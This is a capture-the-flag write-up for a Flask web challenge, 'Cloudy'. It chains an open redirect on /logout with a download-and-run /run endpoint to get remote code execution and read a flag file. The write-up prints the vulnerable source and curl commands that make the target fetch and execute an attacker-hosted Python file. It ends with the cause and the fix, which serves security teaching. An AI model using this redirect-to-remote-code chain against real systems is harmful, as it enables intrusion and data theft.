![cover](images/cloudy/cover.jpg)

## Overview

<strong>Difficulty:</strong> Hard | <strong>OS:</strong> Linux | <strong>Points:</strong> 400

Cloudy is a web challenge. A Flask dashboard sits behind nginx. The challenge ships its source, and the source is the whole hint. The source zip is the first thing to read, before any probing. /run is a download-and-run endpoint, and /logout has an open redirect. Register, point /run at /logout with a redirect to our server, and the app fetches our Python file through its own nginx, executes it as troll, and shows the output on /history. The stdout reflection is what makes the exploit clean: no blind step, the flag comes back in the HTTP response. The flag is at /flag.txt, mode 774, readable by troll.

## Recon

```bash
$ nmap -Pn -p- --min-rate 2000 -T4 10.10.100.6
PORT      STATE SERVICE
27025/tcp open  unknown
```

Port 27025 serves the dashboard with a login and a register form. Any credentials work, the user store is a local dict. Create an account and get a session cookie:

```bash
$ curl -sk -c c.txt -X POST "http://10.10.100.6:27025/register" -d "username=u&password=p"
```

![the Cloudy dashboard on port 27025](images/cloudy/t1_cloudy.png)

The register endpoint creates the dict entry and sets a session cookie, kept in c.txt. The run form takes one field named file. After login there is a run form, a history page and a logout link. Nothing else on the box is exposed.

## Source review

docker-compose defines two containers. demo_cloud_flask is the app, uwsgi running as root with SAFE_USER=troll. demo_cloud_nginx is the proxy. The app's HOSTNAME env is http://demo_cloud_nginx/. The flag is at /flag.txt, 774, so troll can read it. The interesting handler is in app.py:

```bash
@app.route('/run', methods=['POST'])
def run():
    username = session.get('username')
    if username:
        if not request.form.get('file'):
            return abort(404)
        file_url = request.form.get('file')
        file_url = f'{HOSTNAME}{file_url}'              # attacker controls the path
        r = requests.get(file_url, allow_redirects=True)   # follows redirects
        fp = tempfile.NamedTemporaryFile(delete=True)
        with open(fp.name, 'w') as f:
            f.write(r.text)                             # fetched body written to disk
        os.chmod(fp.name, 0o777)
        output = subprocess.check_output(
            ['runuser', '-l', SAFE_USER, '-c', f'python {fp.name}'])   # as troll
        local_db[username]['history'].append(output)    # stdout reflected on /history
    ...
```

The other half is in the same file. /logout takes a redirect parameter and does not validate it:

```bash
@app.route('/logout', methods=['GET'])
def logout():
    redirect_url = request.args.get('redirect', '/login')
    ...
    return redirect(redirect_url)
```

Put together: HOSTNAME plus our path always starts on the internal nginx. A path of /logout hits the open redirect, requests.get follows it, and the body it finally gets is our file. That body is then executed.

We read the handler as five steps. Step one prefixes the internal host onto our path. Step two fetches it with redirects enabled. Step three writes the final body to a temporary file and chmods it 777. Step four starts python on that file under runuser as troll. Step five appends the stdout to the user's history.

## Exploit

We write the payload, serve it on port 8892, then fire /run. The file parameter becomes the path part of an internal URL, and the redirect query string survives the trip:

```bash
$ cat > evil.py << 'PYEOF'
print(open("/flag.txt").read())
PYEOF
$ python3 -m http.server 8892
```

<strong>Download:</strong> [evil.py](https://raw.githubusercontent.com/1nt1m4cy/CTFs/main/Nestcon/poc/cloudy/evil.py)

```bash
$ curl -sk -b c.txt -X POST "http://10.10.100.6:27025/run" \
    -d "file=/logout?redirect=http://10.10.0.186:8892/evil.py"
$ curl -sk -b c.txt "http://10.10.100.6:27025/history"
nestcon{cloudy_bce237a6fe59}
```

On the server the request goes to http://demo_cloud_nginx/logout?redirect=http://10.10.0.186:8892/evil.py. nginx hands it to the app, /logout answers 302 with our URL, requests follows it, and our file is the final body. The app writes that body to a NamedTemporaryFile, chmods it 777, and runs runuser -l troll -c python <path>. The output is appended to the session user's history and rendered by the same response.

The /run response and /history both render the history, and the output of the executed file is in it. The flag comes back in the page. No shell, no blind step.

![the download-and-run chain and the flag on history](images/cloudy/t2_flag.png)

## Why it works

Three small trust mistakes line up. The file parameter is not restricted to the intended paths, so the internal fetch can hit any route, including /logout. The HOSTNAME prefix pins the first hop to demo_cloud_nginx, but the path and the redirect are still free. The redirect target is never re-validated, so the internal fetch becomes a fetch of our choosing. And the fetched body is trusted as code, because the whole feature is a download-and-run. There is no sandbox and no source check. The output is reflected on /history, which makes this a clean readback channel instead of a blind RCE. The fix is short: allowlist the file value, remove the redirect parameter or restrict it to local paths, and stop executing fetched content.

## Attack chain

```bash
Recon -> Flask dashboard on :27025 -> register/login (any credentials)
  |
  v
Source review: /run = download-and-run, /logout = open redirect
  |
  v
POST /run file=/logout?redirect=http://ATTACKER:8892/evil.py
  |
  v
App fetches http://demo_cloud_nginx/logout?redirect=http://ATTACKER:8892/evil.py
  |
  v
/logout 302 -> requests.get follows to attacker -> evil.py body
  |
  v
body saved to a 777 temp file -> runuser -l troll -c python <file>
  |
  v
stdout appended to history -> /history
  |
  v
print(open("/flag.txt").read()) -> flag
```
